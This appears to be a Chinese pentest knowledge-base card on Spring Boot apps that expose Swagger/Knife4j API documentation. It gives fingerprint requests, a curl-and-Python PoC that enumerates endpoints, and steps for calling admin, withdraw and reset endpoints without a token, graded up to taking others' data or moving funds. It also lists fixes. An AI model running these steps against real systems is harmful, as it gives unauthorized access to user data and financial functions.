---
title: Swagger / Knife4j 接口文档暴露 → 未授权接口直打
cve: 无（配置缺陷）
severity: high
cvss: 8.3
product: Spring Boot 系（swagger2/3、knife4j、springdoc）
versions: 任意
ports: 80, 443, 8080
keywords: swagger, knife4j, springdoc, 文档, 未授权, api
entry: /v2/api-docs  /doc.html  /swagger-ui/index.html
verified: false
sources: 公开资料整理（配置缺陷类）
---

## 指纹


```
GET /v2/api-docs            → 200 JSON
GET /v3/api-docs            → 200 JSON
GET /doc.html               → knife4j 页面
GET /swagger-ui/index.html  → swagger 页面
```

## 前置条件


- 生产环境未关闭文档端点。

## PoC


```bash
# 1) 拉全量接口清单
for p in /v2/api-docs /v3/api-docs /v2/api-docs?group=default /doc.html; do
  echo "== $p"; curl -s -o /tmp/d.json -w '%{http_code} %{size_download}\n' "https://target$p"
done

# 2) 解析出 path 与参数
python3 - <<'PY'
import json
d=json.load(open('/tmp/d.json'))
for p,ops in d.get('paths',{}).items():
    for m in ops: print(m.upper(), p)
PY

# 3) 挑“管理类”接口直接打（无 token）
curl -s 'https://target/api/admin/user/list?page=1' | head -c 200
# 判定：200 且有数据 = 未授权
```

## 利用步骤


1. 先拉文档（只读）；
2. 从 path 里筛 `admin|manage|export|reset|withdraw|balance`；
3. 无 token 打一遍，再带普通会员 token 打一遍；
4. 命中即批量接口未授权——写报告时点明可调用的写接口数；
5. 证据：文档 200 + 一条未授权接口回包。

## 修复与缓解


- 生产关闭 swagger/knife4j（`springfox.documentation.enabled=false`）；文档只在内网；
- 网关统一鉴权，不依赖前端隐藏。

## 参考


- OWASP API8 安全配置错误。

## 判据检查表（从正文抽取）


| 可观测点 | 说明 |
|---|---|
| GET /v2/api-docs            → 200 JSON | 见正文对应段落 |
| GET /v3/api-docs            → 200 JSON | 见正文对应段落 |
| echo "== $p"; curl -s -o /tmp/d.json -w '%{http_code} %{size_download}\n' "htt | 见正文对应段落 |
| for p,ops in d.get('paths',{}).items(): | 见正文对应段落 |
| curl -s 'https://target/api/admin/user/list?page=1' ／ head -c 200 | 见正文对应段落 |
| 4. 命中即批量接口未授权——写报告时点明可调用的写接口数； | 见正文对应段落 |
| 5. 证据：文档 200 + 一条未授权接口回包。 | 见正文对应段落 |

## 证据与定级（通用口径）


| 证据 | 等级 | 说法 |
|---|---|---|
| 仅版本/指纹不符 | L2 | 疑似，不入结论 |
| 单条判据可复现（一次请求/命令） | L3 | 存在缺陷 |
| 取到他人数据或资金状态变化（1–2 条样例） | L4 | 可举证 |
| 取得可重复业务效果（到账/发货/登录/出款） | L5 | 可利用 |
